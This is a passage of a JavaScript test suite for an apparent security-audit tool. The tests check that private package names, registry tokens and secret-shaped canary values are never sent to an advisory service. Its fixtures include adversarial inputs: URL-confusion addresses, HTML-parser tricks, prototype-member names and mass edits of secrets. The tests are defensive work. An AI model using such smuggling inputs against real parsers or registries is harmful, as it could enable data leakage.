    'packages/web/package.json': JSON.stringify({ name: '@corp/web', dependencies: { '@corp/core': '^1.0.0', 'corp-lib': '^1.0.0' } }), 'packages/lib/package.json': JSON.stringify({ name: 'corp-lib' }),
  });
  assert.deepEqual(ws.sent, [], 'packages of this repository are not sent'); assert.match(ws.notes, /@corp\/core/); assert.match(ws.notes, /corp-lib/);
  const ignored = await hold({ 'package.json': JSON.stringify({ dependencies: { '@hid/x': '1.0.0' } }), 'app/package.json': JSON.stringify({ dependencies: { '@hid/y': '1.0.0' } }), '.gitignore': '.npmrc\n' }, [], (d) => put(d, { '.npmrc': `@hid:registry=https://npm.corp.example/\n//npm.corp.example/:_authToken=${V.old}\n` }));
  assert.deepEqual(ignored.sent, [], 'an .npmrc that git ignores counts');
  for (const url of ['git@github.com-work:acme/app.git', 'ssh://git@ssh.github.com:443/acme/app.git', 'git@ghe.corp.example:acme/app.git', 'https://user@ghe.corp.example/acme/app']) {
    assert.deepEqual((await hold(uses('Acme/private-deploy'), [], (d) => git(d, 'remote', 'add', 'origin', url))).sent, [], url);
  }
  assert.deepEqual((await hold(uses('acme/private-deploy'), [], (d) => { git(d, 'remote', 'add', 'origin', 'git@github.com:me/app.git'); git(d, 'remote', 'add', 'upstream', 'git@github.com:acme/app.git'); })).sent, [], 'the owner of any remote counts');
  const local = await hold(uses('acme/x'), [], (d) => git(d, 'remote', 'add', 'origin', '/srv/git/app.git'));
  assert.deepEqual(local.sent, []); assert.equal(local.status, 'partial'); assert.match(local.notes, /acme\/x/);
  assert.deepEqual((await hold(uses('acme/priv'), [], (d) => { git(d, 'remote', 'add', 'origin', 'https://github.com/me/a.git'); git(d, 'remote', 'set-url', '--push', 'origin', 'https://github.com/acme/a.git'); })).sent, [], 'an owner only in a push address');
  // a private index or registry, in any place and spelling: no origin is recorded, so nothing is sent
  const REQ = { 'svc/requirements.txt': 'corp-a==1.0\n' };
  const IDX = 'https://pypi.corp.example/simple';
  const py = {
    'own name in pyproject.toml': { ...REQ, 'libs/pyproject.toml': '[project]\nname = "Corp_A"\n' },
    'own name in poetry': { ...REQ, 'libs/pyproject.toml': '[tool.poetry]\nname = \'corp-a\'\n' },
    'own name in setup.cfg': { ...REQ, 'libs/setup.cfg': '[metadata]\nname = corp-a\n' },
    'own name in setup.py': { ...REQ, 'libs/setup.py': 'from setuptools import setup\nsetup(version="1", name="corp.a")\n' },
    'index in an included file': { ...REQ, 'svc/requirements.txt': '-r base.txt\ncorp-a==1.0\n', 'svc/base.txt': `-i ${IDX}\n` },
    'index in another requirements file': { ...REQ, 'requirements-dev.txt': `--index-url=${IDX}\n` },
    'index in dev-requirements.txt': { ...REQ, 'dev-requirements.txt': `-i ${IDX}\n` },
    'index in a requirements folder': { ...REQ, 'requirements/base.txt': `-i ${IDX}\n` },
    'index in requirements.in': { ...REQ, 'svc/requirements.in': `--index-url ${IDX}\n` },
    'glued -i': { 'requirements.txt': `-i${IDX}\ncorp-a==1.0\n` },
    'index from a variable': { 'requirements.txt': '--extra-index-url ${CORP_INDEX}\ncorp-a==1.0\n' },
    'no index': { 'requirements.txt': '--no-index\n--find-links wheels\ncorp-a==1.0\n' },
    'pip.conf': { ...REQ, 'pip.conf': `[global]\nextra-index-url =\n    ${IDX}\n` },
    'Dockerfile': { ...REQ, Dockerfile: `FROM scratch\nRUN pip install -i ${IDX} -r svc/requirements.txt\n` },
    'workflow variable': { ...REQ, '.github/workflows/c.yml': `env:\n  PIP_INDEX_URL: ${IDX}\n` },
    'uv index': { ...REQ, 'pyproject.toml': `[[tool.uv.index]]\nname = "corp"\nurl = "${IDX}"\n` },
    'index after a byte order mark': { 'requirements.txt': `\ufeff-i ${IDX}\ncorp-a==1.0\n` },
    'settings in another encoding': { ...REQ, 'pip.conf': Buffer.from(`[global]\nindex-url = ${IDX}\n`, 'utf16le') },
    'a computed name in setup.py': { ...REQ, 'libs/setup.py': 'from setuptools import setup\nsetup(name=NAME)\n' },
    'uv --default-index': { ...REQ, Dockerfile: `FROM scratch\nRUN uv pip install --default-index ${IDX} -r svc/requirements.txt\n` },
    'pip -i on the next line': { ...REQ, Dockerfile: `FROM scratch\nRUN pip install \\\n    -i ${IDX} \\\n    -r svc/requirements.txt\n` },
    'an index option that is not first': { 'requirements.txt': `--trusted-host pypi.corp.example --index-url ${IDX}\ncorp-a==1.0\n` },
    'a second index in pip.conf': { ...REQ, 'pip.conf': `[global]\nextra-index-url = https://pypi.org/simple\n    ${IDX}\n` },
    'own name with a colon': { ...REQ, 'libs/setup.cfg': '[metadata]\nname: corp-a\n' },
    'own dotted name': { ...REQ, 'libs/pyproject.toml': 'project.name = "corp-a"\n' },
    'own computed name beside another': { ...REQ, 'libs/setup.py': 'from setuptools import setup, Extension\nsetup(name=N, ext_modules=[Extension(name="x", sources=[])])\n' },
    'no setting at all': REQ,
    'only the public index named': { 'requirements.txt': '--index-url https://pypi.org/simple\ncorp-a==1.0\n' },
    'Pipfile source': { ...REQ, Pipfile: `[[source]]\nurl = "${IDX}"\nname = "corp"\n` },
  };
  for (const [why, f] of Object.entries(py)) { const h = await hold(f); assert.deepEqual(h.sent, [], why); assert.match(h.notes, /corp-a/, why); }
  const NPM = { 'web/package.json': JSON.stringify({ dependencies: { 'corp-a': '1.0.0' } }) };
  const REG = 'https://npm.corp.example/';
  const npm = {
    '.npmrc in another folder': { ...NPM, 'api/.npmrc': `registry=${REG}\n` }, 'spaces and quotes': { ...NPM, '.npmrc': `registry = "${REG}"\n` },
    '.yarnrc.yml': { ...NPM, '.yarnrc.yml': `npmRegistryServer: "${REG}"\n` }, '.yarnrc': { ...NPM, '.yarnrc': `registry "${REG}"\n` }, 'bunfig.toml': { ...NPM, 'bunfig.toml': `[install]\nregistry = "${REG}"\n` },
    'npm config in a Dockerfile': { ...NPM, Dockerfile: `FROM scratch\nRUN npm config set registry ${REG}\n` }, 'npm variable in a workflow': { ...NPM, '.github/workflows/c.yml': `env:\n  NPM_CONFIG_REGISTRY: ${REG}\n` },
    'echo to .npmrc in a workflow': { ...NPM, '.github/workflows/c.yml': `steps:\n  - run: echo "@corp:registry=${REG}" >> .npmrc\n` },
    'heredoc .npmrc in a workflow': { ...NPM, '.github/workflows/c.yml': `steps:\n  - run: |\n      cat > .npmrc <<EOF\n      registry=${REG}\n      EOF\n` },
    'npm --registry on the next line': { ...NPM, Dockerfile: `FROM scratch\nRUN npm ci \\\n    --registry=${REG}\n` },
    'a scope in bunfig.toml': { ...NPM, 'bunfig.toml': `[install.scopes]\ncorp = "${REG}"\n` },
    'yarn.lock from a private registry': { ...NPM, 'web/yarn.lock': `corp-a@1.0.0:\n  resolved "${REG}corp-a/-/corp-a-1.0.0.tgz"\n` },
    'no setting at all': NPM,
    'setup-node': { ...NPM, '.github/workflows/c.yml': `with:\n  registry-url: '${REG}'\n` },
  };
  for (const [why, f] of Object.entries(npm)) { const h = await hold(f); assert.deepEqual(h.sent, [], why); assert.match(h.notes, /corp-a/, why); }
  const broken = await hold({ ...NPM, 'libs/package.json': '{ "name": "corp-a",\n<<<<<<< HEAD\n' });
  assert.deepEqual(broken.sent, [], 'the own name in a package.json that is not valid JSON');
  const scoped = await hold({ '.npmrc': `@corp:registry=${REG}\n`, 'package-lock.json': JSON.stringify({ lockfileVersion: 3, packages: { 'node_modules/@corp/x': { version: '1.0.0', resolved: 'https://registry.npmjs.org/@corp/x/-/x-1.0.0.tgz' } } }) });
  assert.deepEqual(scoped.sent, [], 'a private scope counts for a lock entry too');
  assert.deepEqual((await hold({ '.npmrc': `@corp:registry=${REG}\n`, 'i.html': '<script src="https://unpkg.com/@corp/ui@1.0.0"></script>\n' })).sent, [], 'and for a page');
  assert.deepEqual((await hold({ ...NPM, '.gitignore': '.npmrc\n' }, [], (d) => fs.mkdirSync(path.join(d, '.npmrc')))).sent, [], 'a settings file that cannot be read');
  const sparse = await hold({ ...NPM, '.npmrc': `registry=${REG}\n`, 'app/package-lock.json': LOCKED({ lodash: PUB('lodash') }) }, [], (d) => { for (const f of ['.npmrc', 'app/package-lock.json']) { git(d, 'update-index', '--skip-worktree', f); fs.rmSync(path.join(d, f)); } });
  assert.deepEqual(sparse.sent, [], 'a sparse checkout'); assert.equal(sparse.status, 'partial'); assert.match(sparse.notes, /app\/package-lock\.json: tracked but not read/);
  const token = await hold({ 'package.json': JSON.stringify({ dependencies: { [V.github]: '1.0.0', 'Not A Name': '1.0.0' } }), 'sub/package-lock.json': LOCKED({ [V.github]: PUB(V.github) }) });
  const typed = await run(dir, ['--offline', '--public', V.github]); assert.equal(typed.rc, 2); assert.ok(!typed.all.includes(V.github));
  assert.deepEqual(token.sent, [], 'a name with the shape of a secret, or that is no name, is not sent'); assert.ok(!token.notes.includes(V.github));
  // what counts as a recorded public origin, and what does not
  const pub = await hold({
    'package-lock.json': LOCKED({ lodash: PUB('lodash'), chalk: PUB('chalk') }), 'web/package.json': JSON.stringify({ dependencies: { lodash: '^4.0.0' } }),
    'i.html': '<script src="https://unpkg.com/vue@3"></script>\n', Dockerfile: 'FROM nginx:1.27\n', '.github/workflows/c.yml': 'steps:\n  - uses: actions/checkout@v4\n  - uses: github/codeql-action/init@v3\n',
  });
  assert.deepEqual(pub.sent.sort(), ['actions/checkout', 'chalk', 'github/codeql-action', 'lodash', 'nginx', 'vue']); assert.equal(pub.status, 'complete', pub.notes);
  const not = {
    'a scoped name': { '@corp/a': PUB('@corp/a') }, 'another host': { 'corp-a': PUB('corp-a', 'npm.corp.example') },
    'a host that only starts the same': { 'corp-a': PUB('corp-a', 'registry.npmjs.org.corp.example') }, 'a host behind a user name': { 'corp-a': PUB('corp-a', 'registry.npmjs.org@npm.corp.example') },
    'a port': { 'corp-a': PUB('corp-a', 'registry.npmjs.org:8443') }, 'plain http': { 'corp-a': { resolved: 'http://registry.npmjs.org/corp-a/-/corp-a-1.0.0.tgz' } },
    'the address of another package': { 'corp-a': PUB('lodash') }, 'no address': { 'corp-a': {} }, 'a link': { 'corp-a': { resolved: 'libs/a', link: true } }, 'an address that is no text': { 'corp-a': { resolved: { x: 1 } } },
    'another registry of public packages': { 'corp-a': PUB('corp-a', 'registry.yarnpkg.com') }, 'a host behind a query': { 'corp-a': PUB('corp-a', 'npm.corp.example?@registry.npmjs.org') }, 'a host behind a fragment': { 'corp-a': PUB('corp-a', 'npm.corp.example#@registry.npmjs.org') },
    'a hash after the address': { 'corp-a': { resolved: `${PUB('corp-a').resolved}#${'a'.repeat(40)}` } }, 'the file of another version': { 'corp-a': { version: '1.0.1', ...PUB('corp-a') } }, 'the name of another entry': { 'corp-a': { name: 'corp-b', ...PUB('corp-a') } },
    'a name in upper case': { 'Corp-A': PUB('Corp-A') }, 'a bundled package': { 'corp-a': { inBundle: true } },
  };
  for (const [why, e] of Object.entries(not)) { const h = await hold({ 'package-lock.json': LOCKED(e) }); assert.deepEqual(h.sent, [], why); assert.match(h.notes, /corp[-/][ab] \(/i, why); assert.equal(h.status, 'partial', why); }
  assert.deepEqual((await hold({ 'package-lock.json': LOCKED({ 'corp-a': PUB('corp-a') }), 'b/package-lock.json': LOCKED({ 'corp-a': PUB('corp-a', 'npm.corp.example') }) })).sent, [], 'files that disagree');
  assert.deepEqual((await hold({ 'i.html': '<a href="https://npm.corp.example//unpkg.com/corp-a@1"></a> https://xunpkg.com/corp-b@1 https://unpkg.com.corp.example/corp-c@1\n' })).sent, [], 'a CDN name inside another address');
  // a page records no origin at all; a well-known library in the fixed list is sent under the name the tool has for it
  const U = 'https://unpkg.com/corp-a@1/x.js'; const T = `<script src="${U}"></script>`;
  const lure = {
    'a loading tag': T, 'a stylesheet': `<link rel="stylesheet" href="${U}">`, jsdelivr: T.replace('unpkg.com', 'cdn.jsdelivr.net/npm'), combined: '<script src="https://cdn.jsdelivr.net/combine/npm/corp-a@1,npm/corp-b@1"></script>', 'an unknown cdnjs name': '<script src="https://cdnjs.cloudflare.com/ajax/libs/corp-a/1.0.0/x.js"></script>',
    query: '<script src="https://h.example/p?u=//unpkg.com/corp-a@1"></script>', text: `see ${U}`, comment: `<!-- ${T} -->`, 'open comment': `<!-- a --!><textarea>--> ${T}</textarea>`, 'short comment': `<!--><textarea>--> ${T}</textarea>`, 'script text': `<script>var a = "</script\u00a0>"; var b = '${T}';</script>`, plaintext: `<plaintext>a</plaintext>${T}`,
    'another host': '<script src="https://npm.corp.example?@unpkg.com/corp-a@1/x.js"></script>', 'second src': `<script src="/x.js" src="${U}"></script>`, 'open tag': `<script src="${U}"`, 'host in upper case': '<script src="https://UNPKG.com/corp-a@1"></script>', 'a name of built-ins': '<script src="https://unpkg.com/constructor@1"></script>', scope: '<script src="https://unpkg.com/@vue/corp-a@1"></script>',
  };
  for (const [why, x] of Object.entries(lure)) { const h = await hold({ 'i.html': `${x}\n` }); assert.deepEqual(h.sent, [], `no origin: ${why}`); assert.equal(h.status, 'partial', why); assert.match(h.notes, /i\.html|corp-a|constructor/, why); }
  assert.deepEqual((await hold({ 'i.html': `<script src='//unpkg.com/vue@2.6.0'></script>\n<link rel="stylesheet"\n href="https://cdn.jsdelivr.net/npm/bootstrap@4.0.0/dist/css/bootstrap.min.css" integrity="sha384-a+b/c=" crossorigin="anonymous">\n<script defer src="https://unpkg.com/react@16.0.0/umd/react.js" crossorigin></script>\n` })).sent.sort(), ['bootstrap', 'react', 'vue']);
  for (const two of ['src="/x.js" src="https://unpkg.com/vue@2.6.0"', 'src="https://unpkg.com/vue@2.6.0" src="/x.js"']) assert.deepEqual((await hold({ 'i.html': `<script ${two}></script>\n` })).sent, [], 'a tag with two addresses names nothing');
  // any other record for the same name in the repository holds it back
  const GOOD = { 'package-lock.json': LOCKED({ 'corp-a': PUB('corp-a'), lodash: PUB('lodash') }) };
  const manifest = (o) => ({ ...GOOD, 'package.json': JSON.stringify(o) });
  const against = {
    'a git address in the manifest beside it': manifest({ dependencies: { 'corp-a': 'git+ssh://git@git.corp.example/corp-a.git' } }), 'a private address there': manifest({ devDependencies: { 'corp-a': `${REG}corp-a.tgz` } }), 'a folder there': manifest({ optionalDependencies: { 'corp-a': 'file:../corp-a' } }),
    'a short git name': manifest({ dependencies: { 'corp-a': 'corp/corp-a' } }), 'a local archive': manifest({ dependencies: { 'corp-a': 'corp-a.tgz' } }), 'an archive that reads like a version': manifest({ dependencies: { 'corp-a': '1.0.0-a.tgz' } }), 'a peer': manifest({ peerDependencies: { 'corp-a': 'workspace:*' } }), 'an alias': manifest({ dependencies: { 'corp-a': 'npm:lodash@1' } }), 'a version that is no text': manifest({ dependencies: { 'corp-a': { x: 1 } } }),
    'an override': manifest({ overrides: { 'corp-a': 'git+ssh://git@git.corp.example/corp-a.git' } }), 'a nested override': manifest({ overrides: { lodash: { '.': '1.0.0', 'corp-a@^1': 'file:x' } } }), 'a resolution': manifest({ resolutions: { '**/corp-a': `${REG}corp-a.tgz` } }), 'a pnpm override': manifest({ pnpm: { overrides: { 'x>corp-a': 'link:../a' } } }),
    'its own name': { ...GOOD, 'libs/a/package.json': JSON.stringify({ name: 'corp-a' }) }, 'another spelling of its own name': { ...GOOD, 'libs/a/package.json': JSON.stringify({ name: 'Corp_A' }) },
    'a workspace of the lock file': { 'package-lock.json': JSON.stringify({ lockfileVersion: 3, packages: { ...JSON.parse(GOOD['package-lock.json']).packages, 'libs/a': { name: 'corp-a', version: '1.0.0' } } }) },
    'a dependency in the lock file': { 'package-lock.json': JSON.stringify({ lockfileVersion: 3, packages: { ...JSON.parse(GOOD['package-lock.json']).packages, 'node_modules/lodash': { version: '1.0.0', ...PUB('lodash'), dependencies: { 'corp-a': 'git+https://git.corp.example/corp-a.git' } } } }) },
    'the old half of a version 2 lock file': { 'package-lock.json': JSON.stringify({ ...JSON.parse(GOOD['package-lock.json']), lockfileVersion: 2, dependencies: { 'corp-a': { version: '1.0.0', resolved: `${REG}corp-a.tgz` } } }) },
    'an alias under its name': { ...GOOD, 'b/package-lock.json': LOCKED({ 'corp-a': { name: 'lodash', ...PUB('lodash') } }) }, 'an entry without an address': { ...GOOD, 'b/package-lock.json': LOCKED({ 'corp-a': {} }) },
  };
  for (const [why, f] of Object.entries(against)) { const h = await hold(f); assert.deepEqual(h.sent, ['lodash'], `held back: ${why}`); assert.match(h.notes, /not looked up: npm corp-a \(/, why); assert.equal(h.status, 'partial', why); }
  assert.deepEqual((await hold(manifest({ dependencies: { 'corp-a': '^1.0.0' }, peerDependencies: { lodash: '>=1 <3 || 4.x' }, overrides: { 'corp-a': '1.0.0' } }))).sent.sort(), ['corp-a', 'lodash'], 'a range is not a record against a name');
  // an address in the version field of a version 1 lock entry is a record against the name
  for (const version of ['git+ssh://git@git.corp.example/corp-a.git#abc', 'https://npm.corp.example/corp-a.tgz', 'file:../corp-a', 'npm:other@1.0.0', 7]) assert.deepEqual((await hold({ 'package-lock.json': LOCKED({ 'corp-a': PUB('corp-a') }), 'b/package-lock.json': JSON.stringify({ lockfileVersion: 1, dependencies: { 'corp-a': { version, resolved: PUB('corp-a').resolved } } }) })).sent, [], `version 1 lock: ${version}`);
  // names that are also names of built-in object members
  const odd = await hold({ Dockerfile: 'FROM constructor:1.2.3\nFROM toString\nFROM __proto__/x\n', 'i.html': '<script src="https://cdnjs.cloudflare.com/ajax/libs/constructor/1.0.0/x.js"></script>\n' });
  assert.deepEqual(odd.sent, []); assert.equal(odd.status, 'partial'); assert.match(odd.notes, /image constructor/);
  assert.deepEqual((await hold({ 'package-lock.json': LOCKED({ 'corp-a': PUB('corp-a', 'npm.corp.example') }) }, ['--public', 'corp-a'])).sent, ['corp-a'], 'the mark of the user counts over a record');
  const block = await hold({ '.github/workflows/c.yml': 'steps:\n  - run: |\n      uses: actions/checkout@v4\n  - uses: actions/cache@v4\n', Dockerfile: 'FROM scratch\nRUN <<EOF\nFROM nginx:1.19\nEOF\n' });
  assert.deepEqual(block.sent, ['actions/cache'], 'text of a script in a workflow or a Dockerfile is no component');
  assert.deepEqual((await hold(uses('Actions/checkout'))).sent, [], 'the list is exact');
  const dk = await hold({ '.github/workflows/c.yml': `steps:\n  - uses: docker://nginx:1.19.0@sha256:${'a'.repeat(64)}\n` }); assert.deepEqual(dk.sent, ['nginx']); assert.equal(dk.status, 'complete', dk.notes);
  // --public is exact, repeats, and never beats --private
  const pyreq = { 'requirements.txt': 'Corp_A==1.0\nflask==1.0\n', 'package.json': JSON.stringify({ dependencies: { '@open/x': '1.0.0', '@corp/x': '1.0.0', open: '1.0.0' } }), ...uses('acme/tool') };
  const marks = await hold(pyreq, ['--public', 'Flask', '--public', '@open/*,ACME/*']);
  assert.deepEqual(marks.sent.sort(), ['@open/x', 'acme/tool', 'flask']); assert.match(marks.notes, /corp-a/); assert.match(marks.notes, /@corp\/x/); assert.equal(marks.status, 'partial');
  assert.deepEqual((await hold(pyreq, ['--public', '@open', '--public', 'acme,corp'])).sent, [], 'a mark covers only what it spells');
  assert.match((await hold(pyreq, ['--public', 'flsk'])).notes, /--public flsk matches no name in use/);
  const wins = await hold({ ...pyreq, 'sub/package-lock.json': LOCKED({ lodash: PUB('lodash'), chalk: PUB('chalk') }) }, ['--public', 'flask,@open/x,lodash', '--private', 'lodash,flask,@open']);
  assert.deepEqual(wins.sent, ['chalk'], '--private always wins, over a mark and over a record'); assert.equal(wins.status, 'partial');
  for (const flag of ['--private', '--public']) for (const v of ['', ' , ']) assert.equal((await run(dir, ['--offline', flag, v])).rc, 2, `${flag} without a name is a usage error`);
  assert.equal((await run(dir, ['--offline', '--public', '*'])).rc, 2, 'no mark for everything');
  const files = await hold({ 'requirements.txt': 'corp_tool-1.0-py3-none-any.whl\nlibs/other\n./dist/x.tar.gz\ngit+https://git.corp.example/z.git\n' });
  assert.deepEqual(files.sent, [], 'a local file is not a package name'); assert.equal(files.status, 'partial');
  // the default output directory: only the pair, with a warning while git does not ignore it
  const d2 = repo();
  const def = await run(d2, ['--offline']);
  assert.equal(def.rc, 0, def.all);
  const written = git(d2, 'status', '--porcelain', '-uall').trim().split('\n').map((l) => l.slice(3));
  assert.equal(written.length, 2); assert.ok(written.every((w) => /^docs\/ai\/reports\/security-audit-.*\.(md|json)$/.test(w)));
  assert.match(def.stdout, /not ignored by git/);
  put(d2, { 'plain-file': 'x' });
  const bad = await run(d2, ['--offline', '--out', path.join(d2, 'plain-file', 'x')]);
  assert.equal(bad.rc, 2, bad.all); assert.match(bad.all, /cannot be written/); assert.ok(!/Report:/.test(bad.all));
});

// Every text that differs from `s` by one edit: each delimiter put in at each place, put in place of each character, and each character taken out.
const DELIMITERS = [...'/:@?#%&=+\\;,|!*\'"<>()[]{}$^~` ._-', '\t', '\n', '\r', '\0', '\u00a0', '\u200b', '\u3002', '\uff0f', '\ufeff', '//', '..', '%2f', '%40', 'A', '?@', '#@', '@h.example/', 'h.example/'];
function edits(s) {
  const out = new Set();
  for (let i = 0; i <= s.length; i += 1) {
    if (i < s.length) out.add(s.slice(0, i) + s.slice(i + 1));
    for (const d of DELIMITERS) { out.add(s.slice(0, i) + d + s.slice(i)); if (i < s.length) out.add(s.slice(0, i) + d + s.slice(i + 1)); }
  }
  out.delete(s);
  return [...out];
}
test('TEST-9506 no edited form of a public address, and no edited secret, is ever sent', async () => {
  const ask = async (files) => { const o = await osv({}); const x = await audit(repo(files), ['--advisory-url', o.url]); await o.close(); assert.equal(x.rc, 0, x.all); return { sent: o.seen.map((q) => JSON.parse(q.body).package.name).sort(), status: part(x, 'advisories').status, notes: x.json.notes.join('\n') }; };
  const at = (n, v = '1.2.3') => `https://registry.npmjs.org/${n}/-/${n}-${v}.tgz`;
  const lock = (rows) => JSON.stringify({ lockfileVersion: 3, packages: Object.fromEntries(rows.map(([n, e]) => [`node_modules/${n}`, e])) });
  // one name per edited address, all in one lock file, with one good entry as the control
  const good = ['left-pad', { version: '1.2.3', resolved: at('left-pad') }];
  const word = (i) => `corp-${[...String(i)].map((d) => 'abcdefghij'[d]).join('')}`;
  const forms = edits(at('NAME')).map((x, i) => [word(i), x.replaceAll('NAME', word(i))]);
  const rows = forms.map(([n, resolved]) => [n, { version: '1.2.3', resolved }]);
  assert.ok(rows.length > 4000);
  assert.deepEqual((await ask({ 'package-lock.json': lock([good, ...rows]) })).sent, ['left-pad'], 'an edited address');
  // the same entries beside a good one for the same name
  const twice = await ask({ 'package-lock.json': lock([good, ...rows]), 'a/package-lock.json': lock(rows.map(([n]) => [n, { version: '1.2.3', resolved: at(n) }])) });
  assert.deepEqual(twice.sent, ['left-pad'], 'an edited address against a good one'); assert.equal(twice.status, 'partial');
  assert.equal((await ask({ 'package-lock.json': lock(rows.slice(0, 50).map(([n]) => [n, { version: '1.2.3', resolved: at(n) }])) })).sent.length, 50, 'control: the names themselves can be sent');
  // edited versions and edited names keep the good address
  const versions = edits('1.2.3').map((version, i) => [word(i), { version, resolved: at(word(i)) }]);
  const same = edits('1.2.3').map((version, i) => [word(i), { version, resolved: at(word(i), version) }]);
  assert.deepEqual((await ask({ 'package-lock.json': lock(same) })).sent, same.filter(([, e]) => /^\d+\.\d+\.\d+(?:-[0-9A-Za-z.-]+)?$/.test(e.version)).map(([n]) => n).sort(), 'an edited version in the address too');
  const names = edits('corp-a').map((n) => [n, { version: '1.2.3', resolved: at('corp-a') }]);
  assert.deepEqual((await ask({ 'package-lock.json': lock([good, ...versions]) })).sent, ['left-pad'], 'an edited version');
  assert.deepEqual((await ask({ 'package-lock.json': lock([good, ...names]) })).sent, ['left-pad'], 'an edited name');
  // an edited secret as a package name, with the good address of that name
  for (const [kind, v] of Object.entries(CANARY)) {
    const all = [v, v.toLowerCase(), ...edits(v), ...edits(v.toLowerCase())];
    const r = await ask({ 'package-lock.json': lock([good, ...all.map((n) => [n, { version: '1.2.3', resolved: at(n) }])]) });
    assert.deepEqual(r.sent, ['left-pad'], `an edited secret: ${kind}`);
    assert.deepEqual((await ask({ 'package-lock.json': lock([good, ...all.map((x, i) => [word(i), { version: x, resolved: at(word(i), x) }])]) })).sent.filter((n) => n !== 'left-pad' && !/^corp-[a-j]+$/.test(n)), [], `an edited secret as a version: ${kind}`);
  }
  // other files: whatever is edited, only a name the tool itself holds can be sent
  const { collectComponents, decide } = await import(path.join(ROOT, '.aai/scripts/lib/security-advisories.mjs'));
  const sendable = (file, text) => { const c = collectComponents(new Map([[file, text]])); decide(c.components, { ...c }); return c.components.filter((x) => x.held === null).map((x) => x.name); };
  const own = new Set(['actions/checkout', 'nginx', 'vue']);
  const kinds = [
    ['.github/workflows/a.yml', 'actions/checkout@v4', (x) => `steps:\n  - uses: ${x}\n`], ['.github/workflows/a.yml', 'docker://nginx:1.19.0', (x) => `steps:\n  - uses: ${x}\n`],
    ['Dockerfile', 'nginx:1.19.0', (x) => `FROM ${x}\n`], ['compose.yml', 'docker.io/library/nginx:1.19.0', (x) => `image: ${x}\n`],
    ['a.html', 'https://unpkg.com/vue@2.6.0/x.js', (x) => `<script src="${x}"></script>\n`], ['a.html', '<script src="https://unpkg.com/vue@2.6.0/x.js"></script>', (x) => `${x}\n`],
  ];
  for (const [file, base, wrap] of kinds) {
    assert.equal(sendable(file, wrap(base)).length, 1, `control: ${base}`);
    for (const x of edits(base)) for (const n of sendable(file, wrap(x))) assert.ok(own.has(n), `${file}: ${JSON.stringify(x)} sends ${n}`);
    for (const x of edits(base.replace(/actions\/checkout|nginx|vue/, 'corp/corp-a'))) assert.deepEqual(sendable(file, wrap(x)), [], `${file}: ${JSON.stringify(x)}`);
  }
  assert.deepEqual(sendable('requirements.txt', edits('corp-a==1.0').join('\n')), []);
  assert.deepEqual(sendable('package.json', JSON.stringify({ dependencies: Object.fromEntries(edits('corp-a').map((n) => [n, '1.0.0'])) })), []);
});

test('TEST-9506 a name is held back by every record whose meaning is not fully known', async () => {
  const { collectComponents, decide } = await import(path.join(ROOT, '.aai/scripts/lib/security-advisories.mjs'));
  const at = (n) => ({ version: '1.0.0', resolved: `https://registry.npmjs.org/${n}/-/${n}-1.0.0.tgz` });
  const lock = { lockfileVersion: 3, packages: { 'node_modules/corp-a': at('corp-a'), 'node_modules/lodash': at('lodash') } };
  const sent = (files, mentions = {}) => { const c = collectComponents(new Map(Object.entries({ 'package-lock.json': JSON.stringify(lock), ...files })), new Map(Object.entries(mentions))); decide(c.components, c); return [...new Set(c.components.filter((x) => x.held === null).map((x) => x.name))].sort(); };
  const pkg = (o) => ({ 'app/package.json': JSON.stringify(o) });
  assert.deepEqual(sent({}), ['corp-a', 'lodash'], 'control');
  const F = 'file:../x';
  // every key shape, in every field that can say where a package comes from
  const keys = ['corp-a', 'corp-a@1', 'corp-a@^1.0.0', 'corp-a@>=1.0.0', 'corp-a@>=1.0.0 <2', 'corp-a@>1', 'corp-a@<2', 'corp-a@npm:>=1.0.0', 'corp-a@npm:^1', 'corp-a@1 || >2', 'x>corp-a', 'x@>1>corp-a@>=2', 'x@1>y@>=1 <2>corp-a', '**/corp-a', '**/x/**/corp-a', 'x/corp-a@>=1', 'corp-a@*', 'corp-a@', 'corp-a/', ' corp-a ', 'corp-a>', 'Corp_A@>=1', 'corp-a@patch:corp-a@npm%3A1.0.0#~/x.patch', 'x%2Fcorp-a'];
  const fields = { dependencies: (k) => ({ dependencies: { [k]: F } }), overrides: (k) => ({ overrides: { [k]: F } }), 'nested overrides': (k) => ({ overrides: { y: { [k]: F } } }), 'the dot of overrides': (k) => ({ overrides: { [k]: { '.': F } } }), resolutions: (k) => ({ resolutions: { [k]: F } }), 'pnpm.overrides': (k) => ({ pnpm: { overrides: { [k]: F } } }), 'an unknown field': (k) => ({ futureField: { [k]: { from: { path: F } } } }), catalogs: (k) => ({ workspaces: { catalogs: { a: { [k]: F } } } }), 'pnpm.packageExtensions': (k) => ({ pnpm: { packageExtensions: { y: { dependencies: { [k]: F } } } } }) };
  for (const [why, f] of Object.entries(fields)) for (const k of keys) assert.deepEqual(sent(pkg(f(k))), ['lodash'], `${why}: ${JSON.stringify(k)}`);
  // every target that names it, under another key
  const targets = ['file:../corp-a', 'file:./vendor/corp-a-1.0.0.tgz', 'file:./vendor/corp-a-2-1.0.0.tar.gz', 'link:../corp-a', 'portal:../libs/corp-a', 'workspace:corp-a@*', '../corp-a', './corp-a.tgz', 'git+ssh://git@git.corp.example/corp-a.git#v1', 'corp/corp-a', 'github:corp/corp-a#semver:^1', 'https://npm.corp.example/corp-a/-/corp-a-1.0.0-beta.1.tgz', 'file:..%2Fcorp-a', 'patch:corp-a@npm%3A1.0.0#./x.patch', 'npm:@corp/x@npm:corp-a@1', 'exec:./corp-a.js'];
  for (const [why, f] of Object.entries({ dependencies: (v) => ({ dependencies: { y: v } }), overrides: (v) => ({ overrides: { y: v } }), resolutions: (v) => ({ resolutions: { y: v } }), workspaces: (v) => ({ workspaces: [v] }), 'an unknown field': (v) => ({ futureField: [{ y: v }] }) })) for (const v of targets) assert.deepEqual(sent(pkg(f(v))), ['lodash'], `${why}: ${v}`);
  const inLock = (k, e) => ({ 'b/package-lock.json': JSON.stringify({ lockfileVersion: 3, packages: { [k]: e } }) });
  assert.deepEqual(sent(inLock('libs/corp-a', { version: '1.0.0' })), ['lodash'], 'a folder of the lock file');
  assert.deepEqual(sent(inLock('node_modules/y', { version: '1.0.0', resolved: 'https://npm.corp.example/corp-a/-/corp-a-1.0.0.tgz' })), ['lodash'], 'a private address of another entry');
  assert.deepEqual(sent(inLock('node_modules/y', { resolved: '../corp-a', link: true })), ['lodash'], 'the target of a link');
  // files that are not read, or not to the end
  const text = `{ "dependencies": { "corp-a": "${F}" }, <<<`;
  for (const f of ['app/package.json', 'app/package-lock.json', 'app/npm-shrinkwrap.json']) { assert.deepEqual(sent({ [f]: text }), ['lodash'], f); assert.deepEqual(sent({ [f]: [...text].join('\0') }), ['lodash'], `${f} in UTF-16`); }
